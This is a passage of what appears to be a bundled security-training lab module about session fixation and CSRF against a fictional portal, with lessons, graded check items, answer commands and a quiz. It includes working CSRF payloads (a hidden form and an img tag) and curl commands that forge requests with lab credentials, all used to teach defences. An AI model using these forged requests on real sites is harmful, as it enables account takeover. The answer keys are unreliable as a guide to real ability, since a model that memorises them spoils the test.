<td><code>HttpOnly</code>, and repairing the hole</td>
</tr>
<tr>
<td>Guessing</td>
<td>128 random bits</td>
</tr>
<tr>
<td>Malware on the computer, which copies the cookies of the browser</td>
<td>Short limits, signing out, a clean computer</td>
</tr>
<tr>
<td>A file for the support with all requests in it (HAR)</td>
<td>Take the cookies out before you send it</td>
</tr>
</tbody></table></div>
<p>The fourth way is a business. In April 2023, police from 17 countries closed Genesis Market, a shop that sold stolen cookies together with the fingerprint of the browser that they came from. The police action was called Operation Cookie Monster.</p>
<p>What can a portal notice? The same session suddenly comes from another address or with another browser. Bridge writes <code>new-address</code> into its log. It cannot end every such session, because phones change their address all day. But it can ask for the password again before something important, such as a new email address or a payment.</p>
<h2 id="s-fixation-you-have-his-id">Fixation: you have his id</h2>
<p><strong>Session fixation</strong> works the other way round. The thief does not take your id. He gives you one that he knows.</p>
<ol>
<li>The thief thinks of an id, or gets one from the portal.</li>
<li>He brings it into your browser. In this lab with a link: <code>/login?sid=planted-by-a-stranger</code>.</li>
<li>You sign in. The portal connects your name with the id that is already there.</li>
<li>The thief uses the same id. He is you.</li>
</ol>
<p>The cure is one rule: <strong>a new id at every sign-in</strong>. Then the planted id is worth nothing. Two more rules make the attack harder:</p>
<ul>
<li>Never read a session id from the address. Only from the cookie.</li>
<li>Never accept an id that the server did not make. PHP calls this the <em>strict mode</em>.</li>
</ul>
<div class="md-t"><table>
<thead>
<tr>
<th>Setting in <code>/srv/bridge/settings.py</code></th>
<th>Good value</th>
</tr>
</thead>
<tbody><tr>
<td><code>SESSION_NEW_ID_AT_LOGIN</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td><code>SESSION_ID_FROM_URL</code></td>
<td><code>False</code></td>
</tr>
<tr>
<td><code>SESSION_ACCEPT_UNKNOWN_ID</code></td>
<td><code>False</code></td>
</tr>
<tr>
<td><code>SESSION_DELETE_AT_LOGOUT</code></td>
<td><code>True</code></td>
</tr>
<tr>
<td><code>SESSION_IDLE_SECONDS</code></td>
<td><code>900</code>, or <code>15 * 60</code></td>
</tr>
<tr>
<td><code>SESSION_MAX_SECONDS</code></td>
<td><code>28800</code>, or <code>8 * 60 * 60</code></td>
</tr>
</tbody></table></div>
<p>Good frameworks do the first four by themselves. In PHP, you call <code>session_regenerate_id(true)</code> after the sign-in.</p>
<h2 id="s-the-sign-out">The sign-out</h2>
<p>A bad sign-out deletes only the cookie. The page looks right: you are out. But the session on the server lives on. Every copy of the id still works.</p>
<p>You test it like this:</p>
<pre><code>curl -c jar.txt -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://bridge.harbourline.lab/login
cp jar.txt copy.txt
curl -b jar.txt -c jar.txt -d &#39;&#39; https://bridge.harbourline.lab/logout
curl -b copy.txt https://bridge.harbourline.lab/me
</code></pre>
<p><code>-d &#39;&#39;</code> sends an empty POST. If the last command still shows your name, the sign-out is only decoration.</p>
<p>The sign-out must be a POST, not a link. Otherwise a picture on a foreign page could sign you out: <code>&lt;img src=&quot;https://bridge.../logout&quot;&gt;</code>.</p>
<h2 id="s-two-limits">Two limits</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Limit</th>
<th>Helps against</th>
<th>Usual values, OWASP</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Idle</strong>: time without a request</td>
<td>The computer in the library that nobody signed out</td>
<td>2 to 5 minutes for a bank, 15 to 30 minutes for simple things</td>
</tr>
<tr>
<td><strong>Absolute</strong>: time since the sign-in</td>
<td>A thief who keeps the session awake</td>
<td>4 to 8 hours for a working day</td>
</tr>
</tbody></table></div>
<p>The server must check them. A <code>Max-Age</code> in the cookie is not enough, because the cookie belongs to the visitor. He can write a new date.</p>
<p>There is no perfect number. Short limits annoy people, and then they write their password on paper. A shop may let you look around for weeks, but asks for the password again before you pay.</p>
<p>In this lab you do not have to wait. The command <code>labclock +20m</code> moves the clock of the lab forward. It exists only here.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">Session Management Cheat Sheet, OWASP</a></li>
<li><a href="https://cwe.mitre.org/data/definitions/384.html" target="_blank" rel="noopener noreferrer">CWE-384, Session Fixation</a></li>
<li><a href="https://www.justice.gov/archives/opa/pr/criminal-marketplace-disrupted-international-cyber-operation" target="_blank" rel="noopener noreferrer">Genesis Market, US Department of Justice, 2023</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"07-csrf",title:"CSRF: a click for somebody else",summary:"Mary wanted a boat, and got a new email address. A foreign page can send requests in your name, because your browser adds your cookie. See three ways to do it to our own portal, and build the four defences that stop them.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["csrf","samesite","csrf token","fetch metadata","origin","sessions"],objectives:["Explain why a forged request works","Find a forged request in DevTools and in the log","Say what SameSite stops, and what it does not","Protect a form with a token and with fetch metadata"],standards:{cwe:["CWE-352","CWE-650"],owasp:["A01:2025"],rfc:["RFC 9110"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"bridge01",ip:"10.20.4.60"},kits:["web","cookies"],apps:["tide","terminal","editor","files","guide"],open:["tide","terminal"],banner:!1,notify:{title:"From Mary: I did not do that!",body:"I pressed a button on a page about a boat. Now the portal has a wrong email address for me, and my holiday is cancelled. I was signed in all the time, but I never opened my profile. Please test it with my account: mary, Lantern-Quay-7. You are on bridge01, the sudo password is shellschool.",icon:"tide"},web:{sites:[{use:"bridge",settings:{SESSION_COOKIE_SAMESITE:"None",CHANGES_BY_GET:!0,CSRF_TOKENS:!1,FETCH_METADATA_CHECK:!1},show:["SESSION_COOKIE_SAMESITE","CHANGES_BY_GET","CSRF_TOKENS","FETCH_METADATA_CHECK"]},"boat"],start:"https://bridge.harbourline.lab/login"}},checks:[{id:"profile",title:"Sign in as mary in Tidebrowser, and open the page `Profile`. Remember the email address",type:"simulated_state",condition:"sentLike(/^browser\\S* GET https:\\/\\/bridge\\.harbourline\\.lab\\/profile 200/)",see:{t:"How a forged request works",id:"s-how-a-forged-request-works"},near:[{k:"if",cond:"cook(bridge_sid)",html:"You are signed in. Now click <code>Profile</code>."}],hints:["<code>https://bridge.harbourline.lab/login</code>, <code>mary</code>, <code>Lantern-Quay-7</code>.","Then click <code>Profile</code> at the top.",'It says: New passwords are sent to <a href="mailto:mary@harbourline.lab" target="_blank" rel="noopener noreferrer">mary@harbourline.lab</a>.'],learnHtml:"Begin like Mary on that morning: signed in to the portal, with everything in order. The address on this page is important. Links for a new password are sent there.",answer:{steps:['It says: New passwords are sent to <a href="mailto:mary@harbourline.lab" target="_blank" rel="noopener noreferrer">mary@harbourline.lab</a>.']},titleHtml:"Sign in as mary in Tidebrowser, and open the page <code>Profile</code>. Remember the email address"},{id:"claim",title:"Now be Mary: open `https://win-a-boat.example/`, and claim your boat",type:"simulated_state",condition:"store(bridge, users.mary.email == captain@win-a-boat.example)",see:{t:"How a forged request works",id:"s-how-a-forged-request-works"},near:[{k:"if",cond:"sentLike(/POST https:\\/\\/bridge\\S+\\/profile\\/email 303/) && !cook(bridge_sid)",html:"You were not signed in, so nothing happened. Sign in to the portal first, then claim the boat."},{k:"if",cond:"tide.url ~ /win-a-boat/",html:"You are on the page of the stranger. Press the button."}],hints:["Open <code>https://win-a-boat.example/</code> in the same browser. You must be signed in to the portal.","Press <code>Claim my boat</code>.","You land in your own profile. Read the email address."],learnHtml:"Now the page of the stranger. It looks silly and harmless. Press the button, and watch where you land. This is our own test page against our own portal.",answer:{steps:["You land in your own profile.","Read the email address."]},titleHtml:"Now be Mary: open <code>https://win-a-boat.example/</code>, and claim your boat"},{id:"origin",title:"Find the request `email` in the panel `Network`. What stands in its header `Origin`?",type:"answer_submitted",prompt:"Value of the header",accept:["https://win-a-boat.example","win-a-boat.example"],see:{t:"How to see it",id:"s-how-to-see-it"},near:[{k:"ans",v:"https://bridge.harbourline.lab",html:"This is where the request went. Origin says where it came from."},{k:"ans",v:"null",html:"Look at the request <code>email</code> with the method POST, after the click on the boat."}],hints:["<code>DevTools</code>, <code>Network</code>. The first requests are <code>email</code> (POST) and <code>profile</code>. Click <code>email</code>.","Tab <code>Headers</code>, part <code>Request headers</code>, line <code>Origin</code>. If the list is empty, switch on <code>Keep log</code>, and claim the boat again.",'It says <strong><a href="https://win-a-boat.example" target="_blank" rel="noopener noreferrer">https://win-a-boat.example</a></strong>.'],learnHtml:"The portal could have known it. The browser wrote into the request which page was behind it, and no script can change this line. Nobody looked at it.",answer:{v:"https://win-a-boat.example"},titleHtml:"Find the request <code>email</code> in the panel <code>Network</code>. What stands in its header <code>Origin</code>?"},{id:"source",title:"Look at the source of the page with the boat. Which name has its **hidden** field?",type:"answer_submitted",prompt:"Name",accept:["email"],see:{t:"How a forged request works",id:"s-how-a-forged-request-works"},near:[{k:"ans",v:"captain@win-a-boat.example",html:"This is the value. What stands at <code>name=</code>?"},{k:"ans",v:"hidden",html:"This is the type. What stands at <code>name=</code>?"}],hints:["Open the page with the boat, then the menu of Tidebrowser: <code>View page source</code>. Or use curl.","Look for <code>type=&quot;hidden&quot;</code>.","The field is called <strong>email</strong>, exactly like the field on the profile page."],learnHtml:"Look behind the curtain. There is no magic and no virus on this page, only a normal form. Its destination is not the page with the boat, but our portal.",answer:{v:"email"},titleHtml:"Look at the source of the page with the boat. Which name has its <strong>hidden</strong> field?"},{id:"photos",title:"It works even without a click. Open `/photos` on the same page of the stranger, and then your `Leave` in the portal",type:"simulated_state",condition:"store(bridge, leave.1.state == cancelled) && sentLike(/^browser\\S* GET https:\\/\\/bridge\\.harbourline\\.lab\\/leave 200/)",see:{t:"How a forged request works",id:"s-how-a-forged-request-works"},near:[{k:"if",cond:"store(bridge, leave.1.state == cancelled)",html:"It has happened already. Open <code>https://bridge.harbourline.lab/leave</code>, and see for yourself."}],hints:["Sign in to the portal if you are not. Open <code>https://win-a-boat.example/photos</code>.","Then open <code>https://bridge.harbourline.lab/leave</code>.","Holiday number 312 is cancelled."],learnHtml:"A click was needed for the form. For a GET, nothing is needed: the page asks for a &quot;picture&quot;, and the address of this picture is an order to our portal. The picture stays broken, but the order is carried out.",answer:{steps:["Holiday number 312 is cancelled."]},titleHtml:"It works even without a click. Open <code>/photos</code> on the same page of the stranger, and then your <code>Leave</code> in the portal"},{id:"log",title:"How do you notice it? The log `/var/log/bridge/app.log` has a field `site` in each change. Which value has it, when a foreign page was behind it?",type:"answer_submitted",prompt:"Value",accept:["cross-site","site=cross-site"],see:{t:"How to see it",id:"s-how-to-see-it"},near:[{k:"ans",v:"same-origin",html:"That is a change that you made on the page of the portal. Look at the one from the boat."},{k:"ans",v:"https://win-a-boat.example",html:"This is the field <code>origin</code>. What stands at <code>site</code>?"}],hints:["<code>grep leave-cancelled /var/log/bridge/app.log</code>, or the same with <code>email-changed</code>.","Read the last field of the line, <code>site=</code>.","It says <strong>cross-site</strong>."],learnHtml:"Every change stands in the log of the portal, with the header that the browser sent. In normal life all changes come from the portal itself: <code>same-origin</code>. These ones look different.",answer:{v:"cross-site"},titleHtml:"How do you notice it? The log <code>/var/log/bridge/app.log</code> has a field <code>site</code> in each change. Which value has it, when a foreign page was behind it?"},{id:"lax",title:'First defence: `SESSION_COOKIE_SAMESITE = "Lax"`. Restart, sign in, set your email address right again, and claim the boat once more. The browser holds the cookie back',type:"simulated_state",condition:"heldLike(/^POST https:\\/\\/bridge\\.harbourline\\.lab\\/profile\\/email bridge_sid => SameSite=(Lax|Strict)/) && store(bridge, users.mary.email != captain@win-a-boat.example)",see:{t:"Four defences",id:"s-four-defences"},near:[{k:"if",cond:"cook(bridge_sid, sameSite == None)",html:"Your cookie still has the old rule. Restart the service, and sign in again."},{k:"if",cond:"heldLike(/profile\\/email bridge_sid => SameSite/)",html:"The browser held the cookie back. Now set your email address right on the page <code>Profile</code>."},{k:"if",cond:"store(bridge, users.mary.email == captain@win-a-boat.example)",html:"The address of the stranger is still there. Set <code>mary@harbourline.lab</code> on the page <code>Profile</code> first."},{k:"if",cond:"cook(bridge_sid, sameSite == Lax)",html:"Ready. Now claim the boat once more."}],hints:["Change the setting to <code>&quot;Lax&quot;</code>, with quotes. <code>sudo systemctl restart bridge</code>. Sign in again, so that you get a cookie with the new rule.","On the page <code>Profile</code>, set <code>mary@harbourline.lab</code> again.","Then open the boat and claim it once more. You land on the sign-in page, and the address stays right."],learnHtml:"The cookie came along because its rule says <code>None</code>. With <code>Lax</code>, the browser keeps it back when a foreign page sends a form. The portal gets the order, but does not know from whom.",answer:{cmds:[`sudo sed -i 's/^SESSION_COOKIE_SAMESITE.*/SESSION_COOKIE_SAMESITE = "Lax"/' /srv/bridge/settings.py`,"sudo systemctl restart bridge"]},titleHtml:"First defence: <code>SESSION_COOKIE_SAMESITE = &quot;Lax&quot;</code>. Restart, sign in, set your email address right again, and claim the boat once more. The browser holds the cookie back"},{id:"ticket",title:"Is that enough? Sign in again, and use the link on `https://win-a-boat.example/ticket`. Your other holiday is gone",type:"simulated_state",condition:"store(bridge, leave.0.state == cancelled)",see:{t:"Four defences",id:"s-four-defences"},near:[{k:"if",cond:"!cook(bridge_sid)",html:"You are not signed in. Sign in to the portal first."},{k:"if",cond:"sentLike(/GET https:\\/\\/bridge\\S+\\/leave\\/cancel\\?id=311 303/)",html:"The order arrived without your session. Sign in, and click the link again."}],hints:["You must be signed in to the portal.","Open <code>https://win-a-boat.example/ticket</code>, and click <code>Show me my ticket</code>.","You land on the page <code>Leave</code>. Number 311 is cancelled."],learnHtml:"Lax lets links pass, because people want to come from a search and be signed in. The stranger knows this, too. So he uses a link, and the order stands in its address.",answer:{steps:["You land on the page <code>Leave</code>.","Number 311 is cancelled."]},titleHtml:"Is that enough? Sign in again, and use the link on <code>https://win-a-boat.example/ticket</code>. Your other holiday is gone"},{id:"get",title:"Second defence: links must never change anything. Set `CHANGES_BY_GET` to `False`, restart, and try the link again. The answer is **405**",type:"simulated_state",condition:"setting(bridge, CHANGES_BY_GET == False) && sinceRawLike(ticket, /^GET \\/leave\\/cancel[\\s\\S]*=>\\nHTTP\\/\\S+ 405/)",see:{t:"No change by GET",id:"s-no-change-by-get"},near:[{k:"if",cond:"setting(bridge, CHANGES_BY_GET == False)",html:"The setting is active. Now try the link of the stranger again."},{k:"if",cond:"has(/srv/bridge/settings.py, /^CHANGES_BY_GET\\s*=\\s*False/m)",html:"The file is right. Restart the service."}],hints:["<code>CHANGES_BY_GET = False</code>, then restart.","Click the link on <code>https://win-a-boat.example/ticket</code> again.","The answer is <code>405</code>: this method is not allowed here."],learnHtml:"The real mistake is on our side. A GET shall only ask, never change. With this setting, the portal has a button with POST instead of the link, and refuses the old address.",answer:{cmds:["sudo sed -i 's/^CHANGES_BY_GET.*/CHANGES_BY_GET = False/' /srv/bridge/settings.py","sudo systemctl restart bridge","curl -i 'https://bridge.harbourline.lab/leave/cancel?id=311'"]},titleHtml:"Second defence: links must never change anything. Set <code>CHANGES_BY_GET</code> to <code>False</code>, restart, and try the link again. The answer is <strong>405</strong>"},{id:"token",title:"Third defence: set `CSRF_TOKENS` to `True`, and restart. Open your profile and look at the form in `Elements`. What is the name of the new hidden field?",type:"answer_submitted",prompt:"Name",accept:["csrf_token"],see:{t:"The token in the form",id:"s-the-token-in-the-form"},near:[{k:"ans",v:"email",html:"That is the old field. A new one stands above it."},{k:"ans",v:"hidden",html:"This is the type of the field. What is its name?"}],hints:["<code>CSRF_TOKENS = True</code>, restart. Then open <code>Profile</code> in Tidebrowser.","<code>DevTools</code>, <code>Elements</code>: open <code>main</code> and <code>form</code>. Or use <code>View page source</code>.","The new hidden field is called <strong>csrf_token</strong>."],learnHtml:"SameSite looks only at the name of the site. A bad page on another host of our own company would still get through. So each form gets a secret value, which only the pages of the portal contain.",answer:{v:"csrf_token"},titleHtml:"Third defence: set <code>CSRF_TOKENS</code> to <code>True</code>, and restart. Open your profile and look at the form in <code>Elements</code>. What is the name of the new hidden field?"},{id:"without",title:"Forge a request with curl: sign in with a cookie jar, and send a new email address **without** the token. The portal refuses it",type:"simulated_state",condition:"handLike(/^POST \\/profile\\/email [\\s\\S]*\\ncookie: ?[\\s\\S]*=>\\nHTTP\\/\\S+ 403/i)",after:"token",see:{t:"The token in the form",id:"s-the-token-in-the-form"},near:[{k:"if",cond:"handLike(/^POST \\/profile\\/email [\\s\\S]*=>\\nHTTP\\/\\S+ 303/)",html:"You were sent to the sign-in page. The request needs the session: <code>-b jar.txt</code>."},{k:"if",cond:"!setting(bridge, CSRF_TOKENS == True)",html:"The tokens are not switched on yet: <code>CSRF_TOKENS = True</code>, and a restart."},{k:"prog",name:"curl"}],hints:["First a cookie jar: <code>curl -c jar.txt -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; https://bridge.harbourline.lab/login</code>","Then the change: <code>-b jar.txt -d &#39;email=x@win-a-boat.example&#39;</code>, and the address <code>https://bridge.harbourline.lab/profile/email</code>.","The answer is <code>403</code>: the CSRF token is missing or wrong."],learnHtml:"Now you are the attacker with better tools. You even have a valid session, but you send the form without the secret value. This is what the stranger&#39;s page would do, because it cannot read the token.",answer:{cmds:["curl -s -c jar.txt -d 'user=mary&password=Lantern-Quay-7' https://bridge.harbourline.lab/login","curl -i -b jar.txt -d 'email=x@win-a-boat.example' https://bridge.harbourline.lab/profile/email"]},titleHtml:"Forge a request with curl: sign in with a cookie jar, and send a new email address <strong>without</strong> the token. The portal refuses it"},{id:"with",title:"Does the real form still work? Change your email address on the page `Profile`, in Tidebrowser",type:"simulated_state",condition:"sinceRawLike(token, /^POST \\/profile\\/email [\\s\\S]*csrf_token=[0-9a-f]{24}[\\s\\S]*=>\\nHTTP\\/\\S+ 303/i)",see:{t:"The token in the form",id:"s-the-token-in-the-form"},near:[{k:"if",cond:"sinceRawLike(token, /^POST \\/profile\\/email [\\s\\S]*=>\\nHTTP\\/\\S+ 403/)",html:"The form was refused. Perhaps the page was older than the setting. Reload <code>Profile</code>, and send it again."}],hints:["Open <code>Profile</code> in Tidebrowser. Sign in if you have to.","Type <code>mary@harbourline.lab</code> and press <code>Save</code>.","It says: Saved. In <code>Network</code>, tab <code>Payload</code>, you see the field <code>csrf_token</code>."],learnHtml:"A defence that also stops the real users will be switched off by Friday. So test the good case, too. The page contains the token, and the form sends it along. Mary notices nothing.",answer:{steps:["It says: Saved.","In <code>Network</code>, tab <code>Payload</code>, you see the field <code>csrf_token</code>."]},titleHtml:"Does the real form still work? Change your email address on the page <code>Profile</code>, in Tidebrowser"},{id:"meta",title:"Fourth defence: set `FETCH_METADATA_CHECK` to `True`, and restart. Test it with curl: play a browser that says `Sec-Fetch-Site: cross-site`",type:"simulated_state",condition:"setting(bridge, FETCH_METADATA_CHECK == True) && handLike(/^POST [\\s\\S]*\\nsec-fetch-site: ?cross-site[\\s\\S]*=>\\nHTTP\\/\\S+ 403/i)",see:{t:"Look at the origin",id:"s-look-at-the-origin"},near:[{k:"if",cond:"!setting(bridge, FETCH_METADATA_CHECK == True)",html:"Switch it on first: <code>FETCH_METADATA_CHECK = True</code>, and restart the service."},{k:"prog",name:"curl"}],hints:["<code>FETCH_METADATA_CHECK = True</code>, then restart.","The same command as before, with one header more: <code>-H &#39;Sec-Fetch-Site: cross-site&#39;</code>.","<code>curl -i -b jar.txt -H &#39;Sec-Fetch-Site: cross-site&#39; -d &#39;email=x@win-a-boat.example&#39; https://bridge.harbourline.lab/profile/email</code>"],learnHtml:"The last one is the simplest. The browser says how near the sender is, and the server refuses changes from far away. With curl you can write this header yourself. It proves nothing about curl, but it shows how the portal reacts.",answer:{cmds:["sudo sed -i 's/^FETCH_METADATA_CHECK.*/FETCH_METADATA_CHECK = True/' /srv/bridge/settings.py","sudo systemctl restart bridge","curl -i -b jar.txt -H 'Sec-Fetch-Site: cross-site' -d 'email=x@win-a-boat.example' https://bridge.harbourline.lab/profile/email"]},titleHtml:"Fourth defence: set <code>FETCH_METADATA_CHECK</code> to <code>True</code>, and restart. Test it with curl: play a browser that says <code>Sec-Fetch-Site: cross-site</code>"}],flags:[],quiz:[{id:"q1",prompt:"Why does the portal believe the forged request?",options:["The stranger knows the password of Mary","The browser of Mary adds her cookie to it","The stranger has stolen her cookie before","The connection was not encrypted"],correct:1,explanation:"The stranger never sees the cookie. He only makes the browser send a request, and the browser adds the cookie by itself.",promptHtml:"Why does the portal believe the forged request?",optionsHtml:["The stranger knows the password of Mary","The browser of Mary adds her cookie to it","The stranger has stolen her cookie before","The connection was not encrypted"],explHtml:"The stranger never sees the cookie. He only makes the browser send a request, and the browser adds the cookie by itself."},{id:"q2",prompt:"What makes a CSRF token work?",options:["It is encrypted with the password of the user","The browser adds it to each request by itself","The stranger cannot read it, because it stands in a page of the portal","It is so long that no form can hold it"],correct:2,explanation:"The token is in the page, and the same-origin policy forbids a foreign page to read it. If the browser added it by itself, it would be as useless as the cookie.",promptHtml:"What makes a CSRF token work?",optionsHtml:["It is encrypted with the password of the user","The browser adds it to each request by itself","The stranger cannot read it, because it stands in a page of the portal","It is so long that no form can hold it"],explHtml:"The token is in the page, and the same-origin policy forbids a foreign page to read it. If the browser added it by itself, it would be as useless as the cookie."},{id:"q3",prompt:"The cookie has `SameSite=Lax`. Which forged request still works?",options:["A picture whose address changes something","A hidden form with POST","A script that uses fetch with POST","A link whose address changes something"],correct:3,explanation:"A click on a link changes the address bar and is a GET. Lax sends the cookie. So a GET may never change anything.",promptHtml:"The cookie has <code>SameSite=Lax</code>. Which forged request still works?",optionsHtml:["A picture whose address changes something","A hidden form with POST","A script that uses fetch with POST","A link whose address changes something"],explHtml:"A click on a link changes the address bar and is a GET. Lax sends the cookie. So a GET may never change anything."},{id:"q4",prompt:"A forgotten test host, `old.harbourline.lab`, is taken over. Does `SameSite=Strict` protect `bridge.harbourline.lab` against forged requests from there?",options:["No, because Strict works only for GET","Yes, if both use https","Yes, because it is another host","No, because both belong to the same site"],correct:3,explanation:"The site is `harbourline.lab` for both. That is why SameSite is only one layer. A token, or a check of the exact `Origin`, helps here.",promptHtml:"A forgotten test host, <code>old.harbourline.lab</code>, is taken over. Does <code>SameSite=Strict</code> protect <code>bridge.harbourline.lab</code> against forged requests from there?",optionsHtml:["No, because Strict works only for GET","Yes, if both use https","Yes, because it is another host","No, because both belong to the same site"],explHtml:"The site is <code>harbourline.lab</code> for both. That is why SameSite is only one layer. A token, or a check of the exact <code>Origin</code>, helps here."},{id:"q5",prompt:"The server refuses all changes with `Sec-Fetch-Site: cross-site`. Can a script of a stranger write another value into this header?",options:["Yes, but only over http","Yes, with the function fetch","Only after the visitor has agreed to it","No, the browser writes all Sec- headers itself"],correct:3,explanation:"Names that begin with `Sec-` are forbidden for scripts. curl can write anything, but curl does not have the cookie of the victim.",promptHtml:"The server refuses all changes with <code>Sec-Fetch-Site: cross-site</code>. Can a script of a stranger write another value into this header?",optionsHtml:["Yes, but only over http","Yes, with the function fetch","Only after the visitor has agreed to it","No, the browser writes all Sec- headers itself"],explHtml:"Names that begin with <code>Sec-</code> are forbidden for scripts. curl can write anything, but curl does not have the cookie of the victim."}],groups:[{title:"Three forged requests",checks:["profile","claim","origin","source","photos","log"]},{title:"The first two defences",checks:["lax","ticket","get"]},{title:"Token and origin",checks:["token","without","with","meta"]}],walk:`<ol>
<li>Sign in at the portal, and choose <code>Profile</code>.</li>
<li>Open <code>https://win-a-boat.example/</code>, and press the button.</li>
<li><code>DevTools</code>, <code>Network</code>, the request <code>email</code> with the method POST. If the list is too short, switch on <code>Keep log</code> and repeat it.</li>
<li>Menu of Tidebrowser, <code>View page source</code>, on the page with the boat.</li>
<li>Open <code>https://win-a-boat.example/photos</code>, then <code>https://bridge.harbourline.lab/leave</code>.</li>
<li><code>cat /var/log/bridge/app.log</code></li>
<li><code>SESSION_COOKIE_SAMESITE = &quot;Lax&quot;</code>, <code>sudo systemctl restart bridge</code>, sign in, repair the address, claim the boat.</li>
<li>Sign in, then the link on <code>https://win-a-boat.example/ticket</code>.</li>
<li><code>CHANGES_BY_GET = False</code>, restart, the link again.</li>
<li><code>CSRF_TOKENS = True</code>, restart. <code>Profile</code>, then <code>DevTools</code>, <code>Elements</code>.</li>
<li><code>curl -c jar.txt -d &#39;user=mary&amp;password=Lantern-Quay-7&#39; .../login</code>, then <code>curl -i -b jar.txt -d &#39;email=x@win-a-boat.example&#39; .../profile/email</code></li>
<li>Use the form on the page <code>Profile</code>.</li>
<li><code>FETCH_METADATA_CHECK = True</code>, restart, and the command of step 11 with <code>-H &#39;Sec-Fetch-Site: cross-site&#39;</code>.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Why a foreign page can send requests in your name</li>
<li>What such a request looks like in the DevTools and in the log</li>
<li>Four defences, and what each of them does not stop</li>
<li>Why a GET may never change anything</li>
</ul>
<h2 id="s-how-a-forged-request-works">How a forged request works</h2>
<p><strong>CSRF</strong> is short for <em>cross-site request forgery</em>. Many people say &quot;sea surf&quot;.</p>
<ol>
<li>Mary is signed in to the portal. Her browser has the cookie.</li>
<li>In another tab, she opens a page of a stranger.</li>
<li>This page contains a form that is sent <strong>to the portal</strong>. A click on a nice button is enough, or no click at all, if a script sends the form.</li>
<li>The browser sends the request, and adds the cookie of the portal. It does this for every request to the portal, no matter who started it.</li>
<li>The portal sees a valid session, and does what the request says.</li>
</ol>
<p>The stranger does not steal the cookie, and he does not see the answer. He only gives an order, and it is carried out with the rights of Mary. So CSRF is only good for <strong>changes</strong>: a new email address, a transfer, a new user. But a new email address is often enough. The stranger asks for a new password, and it is sent to him.</p>
<p>This is not theory. In 2007, a hole of this kind in Gmail let foreign pages add a filter to a mailbox, which passed mails on. The designer David Airey lost the domain of his business like this for some time.</p>
<p>The whole attack on the page with the boat is a few lines long:</p>
<pre><code>&lt;form method=&quot;post&quot; action=&quot;https://bridge.harbourline.lab/profile/email&quot;&gt;
  &lt;input type=&quot;hidden&quot; name=&quot;email&quot; value=&quot;captain@win-a-boat.example&quot;&gt;
  &lt;button&gt;Claim my boat&lt;/button&gt;
&lt;/form&gt;
</code></pre>
<p>With GET it is even shorter. A picture is enough, and the browser fetches it at once:</p>
<pre><code>&lt;img src=&quot;https://bridge.harbourline.lab/leave/cancel?id=312&quot;&gt;
</code></pre>
<h2 id="s-how-to-see-it">How to see it</h2>
<p>A browser tells the server where a request comes from. A script of a stranger cannot change these headers:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Header</th>
<th>Says</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td><code>Origin</code></td>
<td>The page behind a POST</td>
<td><code>https://win-a-boat.example</code></td>
</tr>
<tr>
<td><code>Referer</code></td>
<td>The page before, sometimes shortened or missing</td>
<td><code>https://win-a-boat.example/</code></td>
</tr>
<tr>
<td><code>Sec-Fetch-Site</code></td>
<td>How near the page is</td>
<td><code>same-origin</code>, <code>same-site</code>, <code>cross-site</code>, <code>none</code></td>
</tr>
</tbody></table></div>
<p><code>none</code> means that you typed the address yourself or used a bookmark. Browsers have been sending <code>Sec-Fetch-Site</code> for years now, but only over https.</p>
<p>Bridge writes the value into its log. A change with <code>site=cross-site</code> is a reason to look closer:</p>
<pre><code>grep &#39;site=cross-site&#39; /var/log/bridge/app.log
</code></pre>
<h2 id="s-four-defences">Four defences</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Defence</th>
<th>Setting</th>
<th>Stops</th>
<th>Does not stop</th>
</tr>
</thead>
<tbody><tr>
<td><code>SameSite</code></td>
<td><code>SESSION_COOKIE_SAMESITE = &quot;Lax&quot;</code></td>
<td>Foreign forms with POST, pictures, scripts</td>
<td>Links with GET, other hosts of the same site</td>
</tr>
<tr>
<td>No change by GET</td>
<td><code>CHANGES_BY_GET = False</code></td>
<td>Links and pictures</td>
<td>Forms with POST</td>
</tr>
<tr>
<td>Token in the form</td>
<td><code>CSRF_TOKENS = True</code></td>
<td>All forged requests</td>
<td>A script inside the own page (XSS)</td>
</tr>
<tr>
<td>Look at the origin</td>
<td><code>FETCH_METADATA_CHECK = True</code></td>
<td>Changes from other sites</td>
<td>Old browsers that do not send the header</td>
</tr>
</tbody></table></div>
<p>Use several of them. Each one has a gap, and the next one closes it.</p>
<h2 id="s-no-change-by-get">No change by GET</h2>
<p>A link, a picture, a search robot, the preview of a chat: they all send GET, and nobody expects that something happens. RFC 9110 calls GET a <strong>safe</strong> method: it only asks.</p>
<p>So &quot;cancel&quot;, &quot;delete&quot; and &quot;sign out&quot; need a POST, with a button. The portal answers a GET to <code>/leave/cancel</code> with <code>405 Method Not Allowed</code>.</p>
<h2 id="s-the-token-in-the-form">The token in the form</h2>
<p>The portal puts a random value into every form, and remembers it in the session:</p>
<pre><code>&lt;input type=&quot;hidden&quot; name=&quot;csrf_token&quot; value=&quot;8f1c09...&quot;&gt;
</code></pre>
<p>When the form comes back, both must be the same. The stranger can copy the form, but not the value: he would have to read the page of the portal, and the same-origin policy forbids it. You will meet this rule in a later lab.</p>
<p>A cookie is added by the browser. The token is not, it must stand in the page. This is the whole difference.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Rule</th>
<th>Why</th>
</tr>
</thead>
<tbody><tr>
<td>Random, and tied to the session</td>
<td>Otherwise the stranger takes a token of his own</td>
</tr>
<tr>
<td>In a field or a header, never only in a cookie</td>
<td>Cookies travel by themselves</td>
</tr>
<tr>
<td>Not in the address</td>
<td>Addresses end up in logs</td>
</tr>
<tr>
<td>For the sign-in form as well</td>
<td>Otherwise somebody can sign you in to <strong>his</strong> account</td>
</tr>
</tbody></table></div>
<p>Every large framework has this built in: Django, Rails, Laravel, Spring. Switch it on, and never switch it off for a single page because &quot;the form does not work&quot;.</p>
